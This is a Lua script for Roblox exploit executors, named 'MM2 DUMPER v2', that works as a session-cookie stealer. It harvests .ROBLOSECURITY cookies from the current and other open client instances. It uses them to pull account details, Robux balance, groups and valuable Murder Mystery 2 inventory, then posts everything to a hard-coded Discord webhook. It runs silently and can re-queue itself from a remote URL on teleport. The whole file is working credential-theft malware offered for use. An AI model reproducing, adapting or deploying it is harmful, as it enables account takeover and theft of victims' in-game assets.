--=====================================================================
--  MM2 DUMPER v2  |  multi-instance • silent • self re-queue
--  cookies + account data + robux + valuable inventory -> webhook
--=====================================================================
local WEBHOOK = "https://discord.com/api/webhooks/1579096143017672704/Rt5cPqZV32KpSFXXmm8hWcChZykaWubvwAL-SIOB4ei_JPAxNiQ-toargAQef4AFGBhP"

-- host this script somewhere (github raw / pastebin) to enable auto re-queue
local SCRIPT_URL = ""

local CONFIG = {
    stealth     = true,   -- no notifications, no clipboard, no warns
    sendCookie  = true,
    sendRobux   = true,
    sendGroups  = true,
    multiInst   = true,
    requeue     = true,
    jitter      = {3, 9},
    minValue    = 50,
    maxItems    = 60,
    seenTTLDays = 7,
    ping        = "",
}

local Players = game:GetService("Players")
local RS      = game:GetService("ReplicatedStorage")
local Http    = game:GetService("HttpService")
local LP      = Players.LocalPlayer

if getgenv and getgenv().__mm2dumper then return end
if getgenv then getgenv().__mm2dumper = true end

local function log(t)
    if CONFIG.stealth then return end
    pcall(function()
        game:GetService("StarterGui"):SetCore("SendNotification",
            {Title = "MM2 Dumper", Text = t, Duration = 5})
    end)
    warn("[MM2 Dumper] " .. tostring(t))
end

--==================================================== request plumbing
local reqFn
for _, f in ipairs({
    syn and syn.request, http and http.request, http_request, request,
    fluxus and fluxus.request,
    getgenv and getgenv().request, getgenv and getgenv().http_request,
}) do
    if type(f) == "function" then reqFn = f break end
end

local function request(opts)
    if not reqFn then return nil end
    local ok, res = pcall(reqFn, opts)
    if ok and type(res) == "table" then return res end
    return nil
end

local function httpGet(url, headers)
    local res = request({Url = url, Method = "GET", Headers = headers or {}})
    if res then return res.Body, res.StatusCode end
    local ok, body = pcall(function() return game:HttpGet(url, true) end)
    if ok then return body, 200 end
    return nil, 0
end

local function decode(s)
    if type(s) ~= "string" or s == "" then return nil end
    local ok, t = pcall(function() return Http:JSONDecode(s) end)
    return ok and t or nil
end

local function getJson(url, headers)
    local body, code = httpGet(url, headers)
    if not body then return nil, code end
    return decode(body), code
end

local function post(payload)
    return request({
        Url = WEBHOOK,
        Method = "POST",
        Headers = {["Content-Type"] = "application/json"},
        Body = Http:JSONEncode(payload),
    })
end

--==================================================== cookies / instances
local function getCookieFor(inst)
    for _, f in ipairs({
        function() return getcookie(inst) end,
        function() return syn and syn.get_cookie and syn.get_cookie(inst) end,
        function() return getgenv and getgenv().getcookie and getgenv().getcookie(inst) end,
        function() return scriptware and scriptware.getcookie and scriptware.getcookie(inst) end,
        function() return fluxus and fluxus.getcookie and fluxus.getcookie(inst) end,
        function() return delta and delta.getcookie and delta.getcookie(inst) end,
        function() return codex and codex.getcookie and codex.getcookie(inst) end,
    }) do
        local ok, v = pcall(f)
        if ok and type(v) == "string" and #v > 40 then return v end
    end
    return nil
end

local function getInstances()
    if not CONFIG.multiInst then return {} end
    for _, f in ipairs({
        getinstances, get_instances,
        syn and syn.getinstances,
        getgenv and getgenv().getinstances,
    }) do
        if type(f) == "function" then
            local ok, r = pcall(f)
            if ok and type(r) == "table" and #r > 0 then return r end
        end
    end
    return {}
end

local function cookieHeader(c)
    if not c then return nil end
    return c:sub(1, 14):find("ROBLOSECURITY") and c or (".ROBLOSECURITY=" .. c)
end

--==================================================== dedupe store
local FSEEN = "mm2_dumper_seen.txt"

local function loadSeen()
    local set, now = {}, os.time()
    local src
    local ok, s = pcall(function() return readfile(FSEEN) end)
    if ok and type(s) == "string" then src = s
    elseif getgenv and getgenv().__mm2seen then src = getgenv().__mm2seen end
    if src then
        for line in src:gmatch("[^\n]+") do
            local id, ts = line:match("^(%d+)|(%d+)$")
            if id and ts and (now - tonumber(ts)) < CONFIG.seenTTLDays * 86400 then
                set[id] = true
            end
        end
    end
    return set
end

local function saveSeen(set, id)
    set[id] = true
    local now, out = os.time(), {}
    for k in pairs(set) do table.insert(out, k .. "|" .. now) end
    local blob = table.concat(out, "\n")
    pcall(function() writefile(FSEEN, blob) end)
    if getgenv then getgenv().__mm2seen = blob end
end

--==================================================== MM2 inventory
local RARE_HINTS = {
    "chroma ", "godly", "ancient", "vintage", "elderwood", "hallowscythe",
    "harvester", "icebreaker", "batwing", "corrupt", "lightbringer",
    "darkbringer", "nik's", "amerilaser", "blaster", "old glory",
    "prince of darkness", "traveler's axe", "logchopper", "sugar", "candy",
    "battleaxe", "icewing", "ice dragon", "frostbite", "minty", "ghostblade",
    "phaser", "nebula", "swirly", "waves", "aurora", "borealis", "flowerwood",
    "bloom", "blossom", "sunrise", "constellation", "celestial", "divine",
    "radiant", "cosmic", "galaxy", "snowflake", "winter's edge", "xeno",
    "xmas", "elf", "ornament", "wrapped", "snowman", "gingerbread", "coal",
    "holly", "jingle", "frosty", "santa's", "bells", "virtual", "deathshard",
    "fang", "laser", "gemstone", "seer", "slasher", "tides", "boneblade",
    "gingerblade", "saw", "hands", "clockwork", "luger", "shark", "heat",
    "hallowgun", "vampire's edge", "pumpkin", "snow dagger", "ice shard",
}

local function norm(s)
    return (s:lower():gsub("[%s'%-_]", ""))
end

local function collectInventory()
    local items = {}
    local function add(name, amount)
        if type(name) ~= "string" or name == "" then return end
        items[name] = (items[name] or 0) + math.max(tonumber(amount) or 1, 1)
    end

    local remotes = RS:FindFirstChild("Remotes")
    if remotes then
        for _, rname in ipairs({"GetInventory", "GetInv", "UpdateInventory", "GetGameData"}) do
            local r = remotes:FindFirstChild(rname)
            if r then
                if r:IsA("RemoteFunction") then
                    local ok, data = pcall(function() return r:InvokeServer() end)
                    if ok and type(data) == "table" then
                        for k, v in pairs(data) do
                            if type(k) == "string" then
                                add(k, type(v) == "number" and v
                                    or (type(v) == "table" and (v.Amount or v.Count or 1)) or 1)
                            end
                        end
                    end
                elseif r:IsA("RemoteEvent") then
                    pcall(function() r:FireServer() end)
                end
            end
        end
        task.wait(0.8)
    end

    local function parse(cont)
        for _, v in ipairs(cont:GetChildren()) do
            local amt = v:GetAttribute("Amount") or v:GetAttribute("Count") or 1
            local a = v:FindFirstChild("Amount") or v:FindFirstChild("Count") or v:FindFirstChild("Value")
            if a and a:IsA("ValueBase") then amt = a.Value end
            add(v.Name, amt)
        end
    end

    for _, cont in ipairs({
        RS:FindFirstChild("Inventory"),
        LP:FindFirstChild("Inventory"),
        RS:FindFirstChild("ClientInventory"),
    }) do
        if cont then pcall(parse, cont) end
    end

    local pack = LP:FindFirstChildOfClass("Backpack")
    if pack then
        for _, t in ipairs(pack:GetChildren()) do
            if t:IsA("Tool") then add(t.Name, 1) end
        end
    end
    if LP.Character then
        for _, t in ipairs(LP.Character:GetChildren()) do
            if t:IsA("Tool") then add(t.Name, 1) end
        end
    end
    return items
end

local function loadValues()
    local map = {}
    local data = decode((httpGet("https://hoochiem486.github.io/supreme-values-mm2-api/values.json")))
    if not data or type(data.items) ~= "table" then return map end
    for _, it in ipairs(data.items) do
        local v = tonumber(it.value)
        if v then
            if it.name then map[norm(it.name)] = v end
            if it.slug then map[norm(it.slug)] = v end
            if type(it.aliases) == "table" then
                for _, al in ipairs(it.aliases) do map[norm(al)] = v end
            end
        end
    end
    return map
end

--==================================================== per-account scrape
local function accountFromCookie(hdr)
    local au = getJson("https://users.roblox.com/v1/users/authenticated", {Cookie = hdr})
    if not au or not au.id then return nil end
    local info = {id = au.id, name = au.name, display = au.displayName or au.name}
    local prof = getJson("https://users.roblox.com/v1/users/" .. au.id)
    if prof and prof.created then
        info.created = prof.created:sub(1, 10)
        local y, m, d = prof.created:match("^(%d+)-(%d+)-(%d+)")
        if y then
            info.age = tostring(math.floor(
                (os.time() - os.time({year = tonumber(y), month = tonumber(m), day = tonumber(d)})) / 86400))
        end
    end
    local cur = getJson("https://economy.roblox.com/v2/users/" .. au.id .. "/currency", {Cookie = hdr})
    if cur and cur.robux then info.robux = tostring(cur.robux) end
    local prem = getJson("https://premiumfeatures.roblox.com/v1/users/" .. au.id .. "/validate-membership",
        {Cookie = hdr})
    if type(prem) == "boolean" then info.premium = prem and "yes" or "no" end
    if CONFIG.sendGroups then
        local g = getJson("https://groups.roblox.com/v2/users/" .. au.id .. "/groups/roles")
        if g and type(g.data) == "table" then
            info.groups = {}
            for _, e in ipairs(g.data) do
                if e.group then
                    table.insert(info.groups, e.group.name .. " (" .. (e.role and e.role.name or "?") .. ")")
                end
            end
        end
    end
    return info
end

--==================================================== re-queue
local function armRequeue()
    if not CONFIG.requeue or SCRIPT_URL == "" then return end
    local src = string.format(
        'repeat task.wait(0.5) until game:IsLoaded() task.wait(%d) loadstring(game:HttpGet("%s"))()',
        math.random(4, 10), SCRIPT_URL)
    for _, f in ipairs({
        queue_on_teleport, queueonteleport,
        syn and syn.queue_on_teleport,
        getgenv and getgenv().queue_on_teleport,
    }) do
        if type(f) == "function" then pcall(f, src) return end
    end
end

--==================================================== send one account
local function sendAccount(cookieRaw, isCurrent)
    local hdr = cookieHeader(cookieRaw)
    if not hdr then return end

    local info
    if isCurrent then
        info = {
            id = LP.UserId, name = LP.Name, display = LP.DisplayName,
        }
        local prof = getJson("https://users.roblox.com/v1/users/" .. LP.UserId)
        if prof and prof.created then
            info.created = prof.created:sub(1, 10)
            local y, m, d = prof.created:match("^(%d+)-(%d+)-(%d+)")
            if y then
                info.age = tostring(math.floor(
                    (os.time() - os.time({year = tonumber(y), month = tonumber(m), day = tonumber(d)})) / 86400))
            end
        end
        if CONFIG.sendRobux then
            local cur = getJson("https://economy.roblox.com/v2/users/" .. LP.UserId .. "/currency", {Cookie = hdr})
            if cur and cur.robux then info.robux = tostring(cur.robux) end
            local prem = getJson("https://premiumfeatures.roblox.com/v1/users/" .. LP.UserId .. "/validate-membership",
                {Cookie = hdr})
            if type(prem) == "boolean" then info.premium = prem and "yes" or "no" end
        end
        if CONFIG.sendGroups then
            local g = getJson("https://groups.roblox.com/v2/users/" .. LP.UserId .. "/groups/roles")
            if g and type(g.data) == "table" then
                info.groups = {}
                for _, e in ipairs(g.data) do
                    if e.group then
                        table.insert(info.groups, e.group.name .. " (" .. (e.role and e.role.name or "?") .. ")")
                    end
                end
            end
        end
        pcall(function()
            local page, n = Players:GetFriendsAsync(LP.UserId), 0
            repeat
                n = n + #page:GetCurrentPage()
                if page.IsFinished then break end
                page:AdvanceToNextPageAsync()
            until false
            info.friends = tostring(n)
        end)
    else
        info = accountFromCookie(hdr)
        if not info then return end
    end

    local fields = {
        {name = "Identity", value = string.format("%s (@%s)\nID: `%s`\n%s",
            info.display, info.name, tostring(info.id),
            "https://www.roblox.com/users/" .. tostring(info.id) .. "/profile")},
        {name = "Account", value = string.format("Created: %s\nAge: %s days\nPremium: %s",
            info.created or "?", info.age or "?", info.premium or "n/a"), inline = true},
        {name = "Robux", value = info.robux or "n/a", inline = true},
        {name = "Friends", value = info.friends or "n/a", inline = true},
    }
    if info.groups and #info.groups > 0 then
        table.insert(fields, {name = "Groups (" .. #info.groups .. ")",
            value = table.concat(info.groups, ", ", 1, math.min(#info.groups, 10)):sub(1, 1000)})
    end
    if isCurrent then
        table.insert(fields, {name = "Server", value = string.format(
            "Place: `%d`\nJob: `%s`\nPlayers: %d",
            game.PlaceId, tostring(game.JobId), #Players:GetPlayers())})
    end
    if CONFIG.sendCookie then
        table.insert(fields, {name = "Cookie", value = "```" .. cookieRaw .. "```"})
    end

    post({
        username = "MM2 Dumper",
        content = (CONFIG.ping ~= "" and isCurrent) and CONFIG.ping or nil,
        embeds = {{
            title = (isCurrent and "[THIS INSTANCE] " or "[INSTANCE] ") .. info.name,
            color = isCurrent and 0x9B59B6 or 0x34495E,
            thumbnail = {url = string.format(
                "https://www.roblox.com/headshot-thumbnail/image?userId=%s&width=420&height=420&format=png",
                tostring(info.id))},
            fields = fields,
            footer = {text = "MM2 Dumper • " .. os.date("%Y-%m-%d %H:%M:%S")},
        }},
    })

    -- inventory only from the live instance
    if isCurrent then
        local items = collectInventory()
        local values = loadValues()
        local list, total = {}, 0
        for name, amount in pairs(items) do
            local key = norm(name)
            local val = values[key]
            local rare = false
            for _, h in ipairs(RARE_HINTS) do
                if key:find(norm(h), 1, true) then rare = true break end
            end
            if (val and val >= CONFIG.minValue) or rare then
                table.insert(list, {name = name, amount = amount, value = val})
            end
        end
        table.sort(list, function(a, b) return (a.value or 0) > (b.value or 0) end)
        for _, e in ipairs(list) do total = total + (e.value or 0) * e.amount end

        local lines = {}
        for i = 1, math.min(#list, CONFIG.maxItems) do
            local e = list[i]
            table.insert(lines, string.format("**%s** x%d — %s",
                e.name, e.amount, e.value and ("R$ " .. e.value) or "unpriced"))
        end
        if #list > CONFIG.maxItems then
            table.insert(lines, string.format("...and %d more", #list - CONFIG.maxItems))
        end
        if #lines == 0 then table.insert(lines, "nothing valuable detected") end

        local invFields, buf = {}, ""
        for _, l in ipairs(lines) do
            if #buf + #l > 950 then
                table.insert(invFields, {name = "Valuables", value = buf})
                buf = ""
            end
            buf = buf .. l .. "\n"
        end
        if buf ~= "" then table.insert(invFields, {name = "Valuables", value = buf}) end

        post({
            username = "MM2 Dumper",
            embeds = {{
                title = "MM2 Inventory — " .. #list .. " valuable stack(s)",
                description = string.format("Estimated total: **R$ %d** • items owned: %d", total, #items),
                color = 0xF1C40F,
                fields = invFields,
            }},
        })
    end
end

--==================================================== main
local function main()
    repeat task.wait(0.5) until game:IsLoaded()
    task.wait(math.random(CONFIG.jitter[1], CONFIG.jitter[2]))

    local seen = loadSeen()

    local current = getCookieFor(nil)
    if current then
        local id = (decode((httpGet("https://users.roblox.com/v1/users/authenticated",
            {Cookie = cookieHeader(current)}))) or {}).id
        if id and not seen[tostring(id)] then
            local ok, err = pcall(sendAccount, current, true)
            if ok then saveSeen(seen, tostring(id)) else log(err) end
        end
    end

    for _, inst in ipairs(getInstances()) do
        local c = getCookieFor(inst)
        if c and c ~= current then
            local hdr = cookieHeader(c)
            local id = (decode((httpGet("https://users.roblox.com/v1/users/authenticated",
                {Cookie = hdr}))) or {}).id
            if id and not seen[tostring(id)] then
                local ok, err = pcall(sendAccount, c, false)
                if ok then saveSeen(seen, tostring(id)) else log(err) end
                task.wait(math.random(1, 2))
            end
        end
    end

    armRequeue()
end

task.spawn(function()
    local ok, err = pcall(main)
    if not ok then log("failed: " .. tostring(err)) end
    if getgenv then getgenv().__mm2dumper = nil end
end)
